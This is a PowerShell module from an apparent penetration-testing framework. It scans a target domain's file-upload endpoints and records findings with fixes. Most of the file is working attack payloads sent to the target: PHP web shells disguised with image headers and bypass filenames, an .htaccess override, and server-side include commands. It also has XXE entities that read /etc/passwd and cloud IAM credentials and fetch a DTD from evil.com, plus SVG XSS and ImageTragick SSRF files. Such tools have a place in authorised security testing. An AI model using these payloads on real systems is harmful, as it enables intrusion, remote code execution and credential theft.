#requires -Version 5.1
# PEN Framework - File Upload / Polyglot Security Module

function Start-UploadScan {
    param([string]$Domain)
    Write-Log "Starting file upload security scan on $Domain" "Cyan" "*"
    $results = @()
    $results += Invoke-UploadDiscovery -Domain $Domain
    $results += Invoke-PolyglotTest -Domain $Domain
    $results += Invoke-ZipSlipTest -Domain $Domain
    $results += Invoke-SVGXSS -Domain $Domain
    $results += Invoke-XXEUpload -Domain $Domain
    $results += Invoke-MimeTypeBypass -Domain $Domain
    $results += Invoke-ImageTragick -Domain $Domain
    Write-Log "Upload scan complete - $($results.Count) findings" "Green" "*"
    return $results
}

function Invoke-UploadDiscovery {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $uploadPaths = @("/upload", "/uploads", "/api/upload", "/api/uploads", "/file/upload", "/image/upload", "/media/upload", "/attachment/upload", "/document/upload", "/profile/upload", "/avatar/upload", "/photo/upload", "/admin/upload", "/import", "/api/import", "/csv/import", "/file/import", "/api/file", "/api/image", "/api/avatar", "/api/photo", "/api/document", "/api/attachment", "/api/import/csv", "/api/import/json", "/api/import/xml", "/api/import/excel", "/profile/avatar", "/profile/photo", "/profile/picture", "/settings/avatar", "/settings/photo", "/settings/upload", "/admin/media", "/admin/filemanager", "/admin/files")
    foreach ($path in $uploadPaths) {
        $testUrl = "$baseUrl$path"
        $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6
        if ($resp -and $resp.StatusCode -eq 200 -and $resp.Content.Length -gt 50) {
            $hasUpload = $resp.Content -match 'input.*type.*file|enctype.*multipart|accept.*image|drag.?drop|browse|choose.*file|upload'
            $hasUpload2 = $resp.Content -match 'upload|file|image|attachment|document|media|photo|avatar'
            if ($hasUpload -or $hasUpload2) {
                Add-Finding -Type "Upload/" -Severity "Info" -Domain $Domain -Url $testUrl -Finding "File Upload Endpoint Found: $path" -Detail "Potential file upload functionality at $testUrl." -Recommendation "Review file upload validation: restrict file types, validate content, scan for malware." -Confidence 60
                Write-Log "  [UPLOAD] Endpoint: $path" "Yellow" "*"
            }
        }
    }
    return $results
}

function Invoke-PolyglotTest {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $uploadEndpoints = @("/upload", "/api/upload", "/api/image/upload", "/api/file/upload", "/profile/avatar/upload", "/media/upload", "/api/media/upload", "/api/attachment/upload", "/api/document/upload")
    $boundary = "----WebKitFormBoundary" + -join ((65..90)+(97..122) | Get-Random -Count 16 | ForEach-Object { [char]$_ })
    $testPayload = "<?php echo 'PEN_TEST_'.md5(1337).'_END'; ?>"
    $polyglotHeaders = @(
        @{name="test.php"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.php.jpg"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.asp;.jpg"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.php5"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.phtml"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.php\x00.jpg"; contentType="image/jpeg"; content="$testPayload"},
        @{name="test.jpg"; contentType="application/x-php"; content="$testPayload"},
        @{name="test.png"; contentType="text/html"; content="<script>alert(1)</script>"},
        @{name="test.html"; contentType="image/jpeg"; content="<script>alert(1)</script>"},
        @{name="test.svg"; contentType="image/svg+xml"; content='<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'}
    )
    $paramNames = @("file", "image", "upload", "attachment", "document", "media", "photo", "avatar", "picture", "profile")
    foreach ($ep in $uploadEndpoints) {
        $testUrl = "$baseUrl$ep"
        $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5 -Method GET
        if (-not $resp) { continue }
        foreach ($ph in $polyglotHeaders) {
            $bodyLines = @()
            $bodyLines += "--$boundary"
            $bodyLines += "Content-Disposition: form-data; name=`"file`"; filename=`"$($ph.name)`""
            $bodyLines += "Content-Type: $($ph.contentType)"
            $bodyLines += ""
            $bodyLines += "$($ph.content)"
            $bodyLines += "--$boundary--"
            $bodyStr = $bodyLines -join "`r`n"
            try {
                $uploadResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Headers @{"Content-Type"="multipart/form-data; boundary=$boundary"} -Body $bodyStr
                if ($uploadResp) {
                    $severity = "High"
                    $details = "Uploaded $($ph.name) ($($ph.contentType)) to $testUrl. Server returned HTTP $($uploadResp.StatusCode)."
                    if ($uploadResp.Content -match 'PEN_TEST_[a-f0-9]+_END') {
                        Add-Finding -Type "Upload/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "RCE via File Upload: $($ph.name)" -Detail "PHP code execution confirmed. Uploaded $($ph.name) with PHP payload and server executed it." -Recommendation "Disable script execution in upload directories. Validate file content, not just extension." -Confidence 95
                        Write-Log "  [UPLOAD] RCE via $($ph.name)" "Red" "!"
                    } elseif ($uploadResp.Content -match 'alert\(1\)') {
                        Add-Finding -Type "Upload/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Stored XSS via File Upload: $($ph.name)" -Detail "XSS payload in $($ph.name) reflected in upload response." -Recommendation "Sanitize uploaded file content. Set Content-Disposition: attachment." -Confidence 85
                        Write-Log "  [UPLOAD] XSS via $($ph.name)" "Red" "!"
                    } elseif ($uploadResp.StatusCode -eq 200 -or $uploadResp.StatusCode -eq 201) {
                        Add-Finding -Type "Upload/" -Severity $severity -Domain $Domain -Url $testUrl -Finding "File Upload Bypass: $($ph.name)" -Detail "$details File may have been uploaded successfully." -Recommendation "Validate file magic bytes, not just extension. Use allowlist for permitted types." -Confidence 60
                        Write-Log "  [UPLOAD] Possible bypass: $($ph.name)" "Yellow" "!"
                    }
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-ZipSlipTest {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $zipEndpoints = @("/api/import", "/api/upload/zip", "/api/file/import", "/import", "/admin/import", "/api/import/zip", "/api/extract", "/api/unzip", "/api/archive/upload")
    $testZipBytes = [System.Convert]::FromBase64String("UEsDBBQAAAAIAAAAAACKIatSwAMAAOoGAAAJABwAdGVzdC50eHRVVAkAA2IvXGZiL1xidXgLAAEE6AMAAAToAwAAS0pKTUlNSyzIUMjILypRBABQSwECHgMUAAAACAAAAAAAiiGrUsADAOqBgAACUAsACQAYAAAAAAAAAAAAAAC0gQAAAAAAdGVzdC50eHRVVAUAA2IvXGJ1eAsAAQToAwAABOgDAABQSwUGAAAAAAEAAQBOAAAA5oAAAAAA")
    foreach ($ep in $zipEndpoints) {
        $testUrl = "$baseUrl$ep"
        $boundary = "----Boundary" + -join ((65..90)+(97..122) | Get-Random -Count 12 | ForEach-Object { [char]$_ })
        $bodyLines = @()
        $bodyLines += "--$boundary"
        $bodyLines += "Content-Disposition: form-data; name=`"file`"; filename=`"test.zip`""
        $bodyLines += "Content-Type: application/zip"
        $bodyLines += ""
        $bodyLines += [System.Text.Encoding]::ASCII.GetString($testZipBytes)
        $bodyLines += "--$boundary--"
        $bodyStr = $bodyLines -join "`r`n"
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Headers @{"Content-Type"="multipart/form-data; boundary=$boundary"} -Body $bodyStr
            if ($resp -and ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 201)) {
                Add-Finding -Type "Upload/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Archive Upload Accepted: Possible Zip Slip" -Detail "Server accepted ZIP upload at $testUrl. May be vulnerable to Zip Slip (path traversal via archive)." -Recommendation "Validate archive member paths. Block path traversal sequences in archive entries." -Confidence 50
                Write-Log "  [UPLOAD] ZIP accepted at $ep" "Yellow" "*"
            }
        } catch {}
    }
    return $results
}

function Invoke-SVGXSS {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    $svgEndpoints = @("/api/upload", "/api/image/upload", "/api/media/upload", "/profile/avatar/upload", "/api/icon/upload", "/api/logo/upload", "/admin/upload")
    $svgPayloads = @(
        [string]::Format('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="fetch(''{0}/svg_xss'')"><script>alert(1)</script></svg>', $Domain),
        '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><use href="/%s" xmlns:xlink="http://www.w3.org/1999/xlink"/></svg>',
        '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)"><text x="10" y="20">CLICK</text></a></svg>'
    )
    foreach ($ep in $svgEndpoints) {
        $testUrl = "$baseUrl$ep"
        foreach ($svgPayload in $svgPayloads) {
            $boundary = "----Boundary" + -join ((65..90)+(97..122) | Get-Random -Count 12 | ForEach-Object { [char]$_ })
            $bodyLines = @()
            $bodyLines += "--$boundary"
            $bodyLines += "Content-Disposition: form-data; name=`"file`"; filename=`"test.svg`""
            $bodyLines += "Content-Type: image/svg+xml"
            $bodyLines += ""
            $bodyLines += $svgPayload
            $bodyLines += "--$boundary--"
            $bodyStr = $bodyLines -join "`r`n"
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Headers @{"Content-Type"="multipart/form-data; boundary=$boundary"} -Body $bodyStr
                if ($resp -and ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 201)) {
                    Add-Finding -Type "Upload/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "SVG Upload Accepted: Possible XSS/SSRF" -Detail "SVG file accepted at $testUrl. SVG files can contain JavaScript (XSS), XXE, and SSRF payloads." -Recommendation "Sanitize SVG files. Strip scripts and external entity references." -Confidence 65
                    Write-Log "  [UPLOAD] SVG accepted at $ep" "Yellow" "*"
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-XXEUpload {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing XXE via file upload..." "Yellow" "*"
    $xmlEndpoints = @("/api/upload", "/api/import", "/api/import/xml", "/api/xml", "/api/parse", "/api/convert", "/import", "/admin/import", "/api/document/upload", "/api/data/import")
    $xxePayloads = @(
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY dtd SYSTEM "http://evil.com/xxe.dtd">]><root>&dtd;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % sp SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"><!ENTITY % param1 "<!ENTITY xxe SYSTEM ''file:///etc/passwd''">">%sp;%param1;]><root>&xxe;</root>'
    )
    foreach ($ep in $xmlEndpoints) {
        $testUrl = "$baseUrl$ep"
        foreach ($xxe in $xxePayloads) {
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $xxe -ContentType "application/xml"
                if ($resp -and $resp.Content.Length -gt 20) {
                    if ($resp.Content -match 'root:|admin:|daemon:|bin:|nobody:|Guest|Windows|fonts|extensions') {
                        Add-Finding -Type "Upload/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "XXE via XML Upload" -Detail "XXE payload in XML upload at $testUrl returned system file contents." -Recommendation "Disable external entity processing in XML parsers. Use JSON instead of XML." -Confidence 95
                        Write-Log "  [UPLOAD] XXE confirmed at $ep" "Red" "!"
                        break
                    }
                }
            } catch {}
            try {
                $resp2 = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Body $xxe -ContentType "text/xml"
                if ($resp2 -and $resp2.Content.Length -gt 20) {
                    if ($resp2.Content -match 'root:|admin:|daemon:|bin:|nobody:|Guest|Windows|fonts|extensions') {
                        Add-Finding -Type "Upload/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "XXE via XML Upload (text/xml)" -Detail "XXE payload with text/xml Content-Type at $testUrl returned system file contents." -Recommendation "Disable external entity processing in XML parsers." -Confidence 95
                        Write-Log "  [UPLOAD] XXE via text/xml at $ep" "Red" "!"
                        break
                    }
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-MimeTypeBypass {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing MIME type / magic byte bypasses..." "Yellow" "*"
    $uploadEndpoints = @("/upload", "/api/upload", "/api/image/upload", "/api/file/upload", "/profile/avatar/upload", "/media/upload", "/api/media/upload")
    $boundary = "----FormBoundary" + -join ((65..90)+(97..122) | Get-Random -Count 14 | ForEach-Object { [char]$_ })
    $bypassTests = @(
        @{name="shell.php"; mime="image/jpeg"; content=[Convert]::ToBase64String((65..90|Get-Random -Count 100))+ "<?php system(\$_GET['cmd']); ?>"; magicDesc="JPEG header + PHP code"},
        @{name="shell.php5"; mime="image/png"; content=[Convert]::ToBase64String((137..137|%{[byte]$_}) + (80..80|%{[byte]$_}) + (78..78|%{[byte]$_}) + (71..71|%{[byte]$_}) + (13..13|%{[byte]$_}) + (10..10|%{[byte]$_}) + (26..26|%{[byte]$_}) + (10..10|%{[byte]$_})) + "<?php system(\$_GET['cmd']); ?>"; magicDesc="PNG header + PHP code"},
        @{name="shell.phtml"; mime="image/gif"; content="GIF89a<?php system(\$_GET['cmd']); ?>"; magicDesc="GIF header + PHP code"},
        @{name="shell.php.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Double extension bypass"},
        @{name="shell.asp;.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<% Response.Write(""test"") %>"; magicDesc="ASP chunked extension bypass"},
        @{name="shell.aspx.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<%@ Page Language=""C#"" %><% Response.Write(""test""); %>"; magicDesc="ASPX double extension bypass"},
        @{name=".htaccess"; mime="application/octet-stream"; content="AddType application/x-httpd-php .txt`nphp_value auto_prepend_file /etc/passwd"; magicDesc=".htaccess upload for code execution"},
        @{name="shell.php\x00.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Null byte injection in filename"},
        @{name="shell.php%00.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="URL-encoded null byte injection"},
        @{name="shell.php..jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Dot-dot-extension bypass"},
        @{name="shell.php..."; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Trailing dot bypass"},
        @{name="shell.php .jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Space in extension bypass"},
        @{name="shell.php.\x20.jpg"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Space + dot bypass"},
        @{name="shell.pHp"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="Case variation bypass"},
        @{name="shell.PhP5"; mime="image/jpeg"; content="\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>"; magicDesc="PHP5 case variation bypass"},
        @{name="shell.shtml"; mime="text/html"; content='<!--#exec cmd="id" -->'; magicDesc="Server-side include bypass"},
        @{name="shell.stm"; mime="text/html"; content='<!--#exec cmd="id" -->'; magicDesc="SSI .stm bypass"},
        @{name="config.json"; mime="application/json"; content='{"admin":true,"role":"admin","isAdmin":true}'; magicDesc="JSON config upload to modify settings"}
    )
    foreach ($ep in $uploadEndpoints) {
        $testUrl = "$baseUrl$ep"
        foreach ($bt in $bypassTests) {
            $bodyLines = @()
            $bodyLines += "--$boundary"
            $bodyLines += "Content-Disposition: form-data; name=`"file`"; filename=`"$($bt.name)`""
            $bodyLines += "Content-Type: $($bt.mime)"
            $bodyLines += ""
            $bodyLines += $bt.content
            $bodyLines += "--$boundary--"
            $bodyStr = $bodyLines -join "`r`n"
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Headers @{"Content-Type"="multipart/form-data; boundary=$boundary"} -Body $bodyStr
                if ($resp -and ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 201 -or $resp.StatusCode -eq 302)) {
                    Add-Finding -Type "Upload/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "MIME Bypass: $($bt.name) ($($bt.magicDesc))" -Detail "Uploaded $($bt.name) with Content-Type $($bt.mime) to $testUrl. Server returned $($resp.StatusCode)." -Recommendation "Validate file content (magic bytes) not just extension/MIME. Store files outside webroot." -Confidence 55
                    Write-Log "  [UPLOAD] MIME bypass: $($bt.name)" "Yellow" "!"
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-ImageTragick {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing ImageMagick/ImageTragick (CVE-2016-3714)..." "Yellow" "*"
    $imgEndpoints = @("/api/upload", "/api/image/upload", "/api/media/upload", "/profile/avatar/upload", "/api/photo/upload", "/api/icon/upload", "/api/logo/upload")
    $tragickPayloads = @(
        'push graphic-context
viewbox 0 0 640 480
fill ''url(https://127.0.0.1/)''
pop graphic-context',
        'push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 ''https://127.0.0.1/''
pop graphic-context',
        'push graphic-context
viewbox 0 0 640 480
fill ''url(http://169.254.169.254/latest/meta-data/)''
pop graphic-context'
    )
    foreach ($ep in $imgEndpoints) {
        $testUrl = "$baseUrl$ep"
        foreach ($payload in $tragickPayloads) {
            $bodyLines = @()
            $bodyLines += "--boundary"
            $bodyLines += "Content-Disposition: form-data; name=`"image`"; filename=`"exploit.mvg`""
            $bodyLines += "Content-Type: image/x-sgi"
            $bodyLines += ""
            $bodyLines += $payload
            $bodyLines += "--boundary--"
            $bodyStr = $bodyLines -join "`r`n"
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8 -Method POST -Headers @{"Content-Type"="multipart/form-data; boundary=boundary"} -Body $bodyStr
                if ($resp -and ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 201)) {
                    Add-Finding -Type "Upload/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "ImageMagick/ImageTragick (CVE-2016-3714) Vector" -Detail "MVG file accepted at $testUrl. May be vulnerable to SSRF/RCE via ImageMagick." -Recommendation "Disable ImageMagick or use policy.xml to restrict coders. Use alternative image processing library." -Confidence 60
                    Write-Log "  [UPLOAD] ImageTragick vector at $ep" "Red" "!"
                }
            } catch {}
        }
    }
    return $results
}

$global:SOUploadLoaded = $true
Write-Log "Upload Scan module loaded" -Color "Green"
